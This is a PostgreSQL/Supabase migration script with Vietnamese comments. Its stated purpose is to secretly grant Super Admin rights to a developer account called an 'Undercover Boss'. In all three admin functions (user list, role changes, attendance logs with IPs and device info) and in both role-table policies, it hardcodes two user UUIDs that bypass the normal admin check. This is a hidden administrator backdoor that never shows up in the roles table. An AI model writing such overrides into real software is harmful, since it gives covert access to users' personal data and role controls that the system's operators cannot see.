-- Cấp quyền Super Admin ngầm cho vongoccuongdev (Undercover Boss)
-- UID: 199b2473-1d81-4721-8696-8c9cb48cae4e

-- 1. Cập nhật lại get_admin_users_list
DROP FUNCTION IF EXISTS get_admin_users_list();
CREATE OR REPLACE FUNCTION get_admin_users_list()
RETURNS TABLE (
    id uuid,
    email varchar,
    role public.app_role,
    created_at timestamptz
) AS $$
DECLARE
    caller_uid uuid;
    is_admin boolean;
BEGIN
    caller_uid := auth.uid();
    
    SELECT EXISTS (
        SELECT 1 FROM public.user_roles ur
        WHERE ur.user_id = caller_uid AND ur.role = 'admin'::public.app_role
    ) INTO is_admin;

    -- Super Admin Override
    IF caller_uid IN ('199b2473-1d81-4721-8696-8c9cb48cae4e'::uuid, '3b94d735-6570-4608-921b-54937ec151be'::uuid) THEN
        is_admin := true;
    END IF;

    IF NOT is_admin THEN
        RAISE EXCEPTION 'Access denied. Must be an admin.';
    END IF;

    RETURN QUERY
    SELECT 
        u.id,
        u.email::varchar AS email,
        r.role,
        u.created_at
    FROM auth.users u
    JOIN public.user_roles r ON u.id = r.user_id
    ORDER BY u.created_at DESC;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, auth;

-- 2. Cập nhật lại update_user_role
DROP FUNCTION IF EXISTS update_user_role(uuid, text);
CREATE OR REPLACE FUNCTION update_user_role(target_user_id uuid, new_role text)
RETURNS boolean AS $$
DECLARE
    caller_uid uuid;
    is_admin boolean;
BEGIN
    caller_uid := auth.uid();
    
    SELECT EXISTS (
        SELECT 1 FROM public.user_roles ur
        WHERE ur.user_id = caller_uid AND ur.role = 'admin'::public.app_role
    ) INTO is_admin;

    -- Super Admin Override
    IF caller_uid IN ('199b2473-1d81-4721-8696-8c9cb48cae4e'::uuid, '3b94d735-6570-4608-921b-54937ec151be'::uuid) THEN
        is_admin := true;
    END IF;

    IF NOT is_admin THEN
        RAISE EXCEPTION 'Access denied. Must be an admin.';
    END IF;

    IF caller_uid = target_user_id THEN
        RAISE EXCEPTION 'Bạn không thể tự đổi quyền của chính mình.';
    END IF;

    UPDATE public.user_roles 
    SET role = new_role::public.app_role, updated_at = now()
    WHERE user_id = target_user_id;

    RETURN true;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, auth;

-- 3. Cập nhật lại get_admin_attendance_logs
DROP FUNCTION IF EXISTS get_admin_attendance_logs();
CREATE OR REPLACE FUNCTION get_admin_attendance_logs()
RETURNS TABLE (
    id uuid,
    user_email varchar,
    check_in_time timestamptz,
    check_out_time timestamptz,
    overtime_hours numeric,
    ip_address text,
    device_info text
) AS $$
DECLARE
    caller_uid uuid;
    is_admin boolean;
BEGIN
    caller_uid := auth.uid();

    SELECT EXISTS (
        SELECT 1 FROM public.user_roles ur
        WHERE ur.user_id = caller_uid AND ur.role = 'admin'::public.app_role
    ) INTO is_admin;

    -- Super Admin Override
    IF caller_uid IN ('199b2473-1d81-4721-8696-8c9cb48cae4e'::uuid, '3b94d735-6570-4608-921b-54937ec151be'::uuid) THEN
        is_admin := true;
    END IF;

    IF NOT is_admin THEN
        RAISE EXCEPTION 'Access denied. Must be an admin.';
    END IF;

    RETURN QUERY
    SELECT 
        a.id,
        u.email::varchar AS user_email,
        a.check_in_time,
        a.check_out_time,
        a.overtime_hours,
        a.ip_address,
        a.device_info
    FROM public.attendance_logs a
    LEFT JOIN auth.users u ON a.user_id = u.id
    ORDER BY a.check_in_time DESC
    LIMIT 1000;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;

-- Cập nhật RLS cho admin_notifications, destruction_tracking, contacts nếu cần
-- Tuy nhiên các bảng này thường được access qua client với RLS
-- Ta cập nhật RLS policies:
DROP POLICY IF EXISTS "Admins can read all roles" ON public.user_roles;
CREATE POLICY "Admins can read all roles" ON public.user_roles
    FOR SELECT
    USING (
        auth.uid() IN ('199b2473-1d81-4721-8696-8c9cb48cae4e'::uuid, '3b94d735-6570-4608-921b-54937ec151be'::uuid)
        OR EXISTS (SELECT 1 FROM public.user_roles WHERE user_id = auth.uid() AND role = 'admin')
    );

DROP POLICY IF EXISTS "Admins can manage roles" ON public.user_roles;
CREATE POLICY "Admins can manage roles" ON public.user_roles
    FOR ALL
    USING (
        auth.uid() IN ('199b2473-1d81-4721-8696-8c9cb48cae4e'::uuid, '3b94d735-6570-4608-921b-54937ec151be'::uuid)
        OR EXISTS (SELECT 1 FROM public.user_roles WHERE user_id = auth.uid() AND role = 'admin')
    );
